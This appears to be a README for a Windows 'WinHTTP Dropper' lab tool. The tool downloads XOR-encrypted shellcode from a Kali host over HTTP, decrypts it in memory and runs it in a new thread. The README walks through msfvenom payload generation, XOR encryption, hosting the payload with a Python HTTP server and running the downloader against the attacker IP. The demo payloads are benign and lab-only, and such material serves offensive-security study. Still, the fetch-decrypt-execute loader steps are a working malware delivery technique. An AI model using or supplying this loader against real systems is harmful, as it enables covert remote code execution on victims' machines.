![Demo](demo.gif)

# WinHTTP Dropper

Downloads an XOR-encrypted x64 payload over HTTP, decrypts it in memory, and executes it in a new thread.

The demo uses a benign `notepad.exe` payload.

## Lab setup

- Windows 10 x64 VM
- Visual Studio Build Tools with MSVC and Windows SDK
- Kali VM
- Python3 on Kali
- MSFvenom on Kali
- Both VMs are must be able to reach each other (before running, recheck it via - ping)

## How it works

1. `WinHttpOpen` creates an HTTP session.
2. `WinHttpConnect` connects to the Kali VM.
3. `WinHttpOpenRequest` creates a `GET` request.
4. `WinHttpSendRequest` sends the request.
5. `WinHttpReceiveResponse` receives the response.
6. `WinHttpQueryHeaders` checks for HTTP status `200`.
7. `WinHttpReadData` reads the encrypted payload.
8. The payload is decrypted with XOR key `0x5A`.
9. `VirtualAlloc` allocates RW memory.
10. `memcpy` copies the payload.
11. `VirtualProtect` changes the memory to RX.
12. `CreateThread` starts execution.
13. The thread handle and memory are released.

## Build

```powershell
cl /std:c++20 /EHsc /W4 downloader.cpp /Fe:downloader.exe
```

## Prepare the payload on Kali

```bash
mkdir -p ~/http-dropper
cd ~/http-dropper
```

Generate the benign Notepad payload:

```bash
msfvenom -p windows/x64/exec CMD=notepad.exe EXITFUNC=thread -f raw -o notepad.bin
```

Encrypt it:

```bash
python3 xor_encrypt.py notepad.bin notepad.xor 0x5A
```

Get the encrypted payload size:

```bash
stat -c%s notepad.xor
```

Start the HTTP server:

```bash
python3 -m http.server 8050
```

## Run the downloader

Syntax:

```powershell
downloader.exe KALI_IP PORT PAYLOAD_PATH PAYLOAD_SIZE
```

Example:

```powershell
downloader.exe 192.168.56.107 8050 /notepad.xor 279
```

Find the Kali IP:

```bash
ip -4 addr
```

If the payload size is different, use the exact size printed by `stat`.

## Another benign payload

Example with `calc.exe`:

```bash
msfvenom -p windows/x64/exec CMD=calc.exe EXITFUNC=thread -f raw -o calc.bin
python3 xor_encrypt.py calc.bin calc.xor 0x5A
stat -c%s calc.xor
python3 -m http.server 8050
```

Run it on Windows:

```powershell
downloader.exe 192.168.56.107 8050 /calc.xor ACTUAL_SIZE
```

Use only known payloads in an isolated VM lab!